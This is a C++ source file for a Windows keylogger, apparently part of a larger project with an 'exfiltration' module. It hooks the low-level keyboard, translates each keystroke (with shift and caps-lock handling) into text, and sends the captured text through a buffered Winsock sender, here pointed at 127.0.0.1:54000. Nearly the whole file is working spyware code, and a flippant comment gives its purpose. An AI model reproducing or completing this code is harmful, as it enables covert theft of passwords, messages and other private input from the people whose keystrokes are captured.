// This file is for getting the magoober on that madombler.

#include <windows.h>
#include <string>
#include "qwerty.h"
#include <fstream>
#include "../exfiltration/buffered_sender.h"
#include "../exfiltration/winsockClient.h"

HHOOK g_hKeyboardHook = nullptr;
BufferedSender keylog_sender(64, 3000);

// Shift and Caps Lock Key States
bool g_ShiftPressed = false;
bool g_CapsLock = false;


void LogKeystroke(std::string input) {
	keylog_sender.AddDataToSend(input);
}

std::string TranslateKey(DWORD vkCode, bool shift, bool caps) {
	WORD buffer = 0;

	// Special keys first
	switch (vkCode) {
	case VK_RETURN:  return "\n";
	case VK_BACK:    return "[BACKSPACE]";
	case VK_TAB:     return "[TAB]";
	case VK_SPACE:   return " ";
	case VK_DELETE:  return "[DEL]";
	case VK_ESCAPE:  return "[ESC]";
	case VK_UP:      return "[UP]";
	case VK_DOWN:    return "[DOWN]";
	case VK_LEFT:    return "[LEFT]";
	case VK_RIGHT:   return "[RIGHT]";
	case VK_SHIFT:
	case VK_LSHIFT:
	case VK_RSHIFT:
	case VK_CONTROL:
	case VK_LCONTROL:
	case VK_RCONTROL:
	case VK_MENU:
	case VK_LMENU:
	case VK_RMENU:   return ""; // Don't log modifier keys alone
	}

	// Handle alphanumeric keys
	BYTE keyboardState[256] = { 0 };
	keyboardState[VK_SHIFT] = shift ? 0x80 : 0;
	keyboardState[VK_CAPITAL] = caps ? 0x01 : 0;

	// Map virtual key to scan code, then convert to ASCII 
	UINT scanCode = MapVirtualKey(vkCode, MAPVK_VK_TO_VSC);

	if (ToAscii(vkCode, scanCode, keyboardState, &buffer, 0) > 0) {
		char character = static_cast<char>(buffer & 0xFF);
		return std::string(1, character);
	}

	// Fallback for unmapped keys
	char fallback[32];
	snprintf(fallback, sizeof(fallback), "[%02X]", vkCode);
	return std::string(fallback);
}

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
	// https://learn.microsoft.com/en-us/windows/win32/winmsg/lowlevelkeyboardproc
	// Check if input is applicable keyboard input, and passes it on without processing if not.
	if (nCode < 0 || nCode != HC_ACTION) {
		return CallNextHookEx(nullptr, nCode, wParam, lParam);
	}

	KBDLLHOOKSTRUCT* KeyboardStateStruct = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);

	if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
		DWORD vkCode = KeyboardStateStruct->vkCode; // Pull the key code of the key that has been pressed.

		// Registers if the shift key was pressed.
		if (vkCode == VK_SHIFT || vkCode == VK_LSHIFT || vkCode == VK_RSHIFT) {
			g_ShiftPressed = true;
		}
		// Checks if Caps Lock was pressed and updates state based on Caps Lock state.
		// https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-getkeystate
		if (vkCode == VK_CAPITAL) { // This can break if caps lock is held or application starts with caps lock [future fix]
			g_CapsLock = !g_CapsLock;
		}

		LogKeystroke(TranslateKey(vkCode, g_ShiftPressed, g_CapsLock)); // Yet to be implemented
	}

	// If shift stops getting pressed then set the shift key bool to false.
	if (wParam == WM_KEYUP || wParam == WM_SYSKEYUP) {
		DWORD vkCode = KeyboardStateStruct->vkCode;
		if (vkCode == VK_SHIFT || vkCode == VK_LSHIFT || vkCode == VK_RSHIFT) {
			g_ShiftPressed = false;
		}
	}

	return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

void InstallHook() {

	if (!InitializeWinsockClient("127.0.0.1", 54000)) {
		return;
	}

	// hooks the low level keyboard driver.
	// https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-callnexthookex
	g_hKeyboardHook = SetWindowsHookEx(
		WH_KEYBOARD_LL,
		LowLevelKeyboardProc,
		GetModuleHandle(nullptr),
		0
	);

    keylog_sender.StartAutoFlush(100);

	// Logging if no work good
	if (!g_hKeyboardHook) {
		LogKeystroke("[Failed to Install Hook]");
		return;
	}


	// this keeps it running in the background (else it would stop after a few seconds)
	MSG msg;
	BOOL result;
	while ((result = GetMessage(&msg, nullptr, 0, 0)) > 0) {
		TranslateMessage(&msg);
		DispatchMessage(&msg);
	}

	if (result == -1) {
		LogKeystroke("[Error]");
	}

	LogKeystroke("[Finished]");
	keylog_sender.StopAutoFlush();
	keylog_sender.FlushRemaining();
	UnhookWindowsHookEx(g_hKeyboardHook);
	CloseWinsockClient();
}